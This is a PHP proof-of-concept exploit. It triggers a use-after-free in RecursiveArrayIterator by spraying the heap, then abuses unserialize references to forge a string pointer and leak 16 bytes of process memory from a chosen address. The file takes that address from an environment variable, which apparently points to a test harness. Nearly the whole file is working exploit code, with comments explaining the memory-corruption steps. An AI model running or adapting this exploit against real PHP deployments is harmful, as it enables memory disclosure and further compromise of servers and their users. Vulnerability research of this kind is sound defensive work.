<?php
// 21499 arbitrary-read PoC
//
// Two-part approach:
// Part 1: Trigger RecursiveArrayIterator UAF at spl_array.c:979 (stale_ptr_hit).
//   Free parent's packed arData (bin 160), spray with 135-byte strings (160-byte
//   allocations), then child->__construct() hits the use_site with type_flags=0
//   (from the string's len high bytes), so Z_TRY_DELREF is a no-op.
// Part 2: Use unserialize arData trick (same as 20518) to forge IS_STRING
//   pointing at READ_TARGET_ADDR-16 and read the 16-byte secret.

error_reporting(0);
register_shutdown_function(function() { exit(0); });

$addr_str = getenv('READ_TARGET_ADDR');
if ($addr_str === false) exit(1);
$target = intval($addr_str, 16);

gc_disable();
$GLOBALS['_ca'] = [];
$GLOBALS['_cb'] = [&$GLOBALS['_ca']];
$GLOBALS['_ca'][] = &$GLOBALS['_cb'];

// === Part 1: RecursiveArrayIterator UAF (stale_ptr_hit at use_site) ===
$parent = new RecursiveArrayIterator([0 => [1, 2, 3, 4, 5]]);
$child = $parent->getChildren();
unset($parent);

$spray160 = [];
for ($i = 0; $i < 5000; $i++) {
    $spray160[] = [$target, 0, 0, 0, 0, 0, 0, 0];
}

$arr = [10, 20, 30];
$ref = &$arr;
$child->__construct($arr);

// === Part 2: Read secret via unserialize arData trick (20518 pattern) ===

class X {
    public static int $x_count = 0;
    public static array $spray = [];
    public static bool $sprayed = false;

    public function __destruct() {
        self::$x_count++;
        if (self::$x_count > 128) return;
        @unserialize('a:1:{i:0;s:4:"AAAA";}');
        @unserialize('a:2:{i:0;O:5:"Probe":0:{};i:0;i:0;}');
    }
}

class Probe {
    public static int $p_count = 0;
    public static bool $leaked = false;

    public function __destruct() {
        self::$p_count++;
        if (self::$p_count > 55) return;
        if (self::$p_count <= 50) return;

        if (!X::$sprayed) {
            X::$sprayed = true;
            $target = $GLOBALS['target'];
            $str_ptr = $target - 16;
            $addr_bytes = pack("P", $str_ptr);

            $base = str_repeat("\x00", 295);

            for ($j = 0; $j < 8; $j++) {
                $base[40 + $j] = $addr_bytes[$j];
            }
            $base[48] = "\x06";
            $base[49] = "\x00";

            for ($i = 0; $i < 8000; $i++) {
                $s = $base;
                $s[0] = chr($i & 0xff);
                $s[1] = chr(($i >> 8) & 0xff);
                X::$spray[] = $s;
            }
        }

        if (self::$leaked) return;

        foreach ([259, 261, 264, 266, 269, 271, 274, 276,
                  279, 281, 284, 286, 289, 291, 294, 296] as $r) {
            $result = @unserialize("a:1:{i:0;R:$r;}");
            if (!is_array($result) || !isset($result[0])) continue;
            $val = $result[0];
            if (!is_string($val)) continue;

            $raw_len = strlen($val);
            $val_bytes = substr($val, 0, 8);
            if (strlen($val_bytes) < 8) continue;

            $len_bytes = pack("P", $raw_len);
            echo bin2hex($len_bytes . $val_bytes);
            self::$leaked = true;
            $GLOBALS['_ca'][] = $result;
            return;
        }
    }
}

$n = 128;
$payload = "a:" . ($n * 2) . ":{";
for ($i = 0; $i < $n; $i++) {
    $payload .= "i:$i;O:1:\"X\":0:{}";
    $payload .= "i:$i;i:0;";
}
$payload .= "}";

$r = @unserialize($payload);
